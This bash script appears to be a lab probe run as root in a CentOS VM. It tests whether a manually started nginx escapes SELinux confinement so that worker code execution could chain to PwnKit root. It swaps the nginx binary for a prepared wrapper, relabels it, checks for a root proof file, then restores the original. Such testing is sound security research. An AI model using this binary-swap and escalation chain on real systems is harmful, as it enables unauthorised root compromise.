#!/bin/bash
# vm310_selinux_probe4.sh — run INSIDE the CentOS 7.9 VM as root over SSH.
# PH10-VM310-04: nginx started manually from a root shell (panel/init-script style, NOT via systemd)
# inherits unconfined_t -> worker RCE in that context is NOT blocked by SELinux -> PwnKit full root.
echo "=== vm310_selinux_probe4 begin $(date -u +%Y-%m-%dT%H:%M:%SZ) ==="
echo "--- current"
getenforce
getsebool httpd_tmp_exec
rpm -q nginx polkit
ps -eo user,pid,label,args | grep -E "nginx: " | grep -v grep | head -3
echo "## my shell context:"; id -Z

echo "--- [E2] stop systemd nginx, start nginx manually from root shell"
systemctl stop nginx
sleep 0.5
/usr/sbin/nginx -c /etc/nginx/nginx.conf
sleep 1
ps -eo user,pid,label,args | grep -E "nginx: " | grep -v grep | head -5
ss -lntp | grep :80

echo "--- [E3] worker RCE in manual context: swap binary with uid-997 wrapper, run manually"
pkill -x nginx 2>/dev/null
sleep 0.5
cp -a /usr/sbin/nginx /usr/sbin/nginx.real
cp -f /tmp/pk_httpd/fake_nginx /usr/sbin/nginx
chcon -t httpd_exec_t /usr/sbin/nginx
rm -f /tmp/pk_httpd/root_proof.txt
/usr/sbin/nginx -c /etc/nginx/nginx.conf 2>&1 | head -3
sleep 1
echo "## proof file:"
ls -la /tmp/pk_httpd/root_proof.txt 2>&1
cat /tmp/pk_httpd/root_proof.txt 2>&1 | head -3
echo "## AVC:"
grep -a avc: /var/log/audit/audit.log | tail -3 | cut -c1-300

echo "--- restore systemd nginx"
pkill -x nginx 2>/dev/null
sleep 0.3
rm -f /usr/sbin/nginx
mv /usr/sbin/nginx.real /usr/sbin/nginx
restorecon -v /usr/sbin/nginx 2>&1
systemctl start nginx 2>&1 | head -2
sleep 1.5
systemctl is-active nginx
ps -eo user,pid,label,args | grep -E "nginx: " | grep -v grep | head -4
getsebool httpd_tmp_exec
echo "=== vm310_selinux_probe4 end ==="
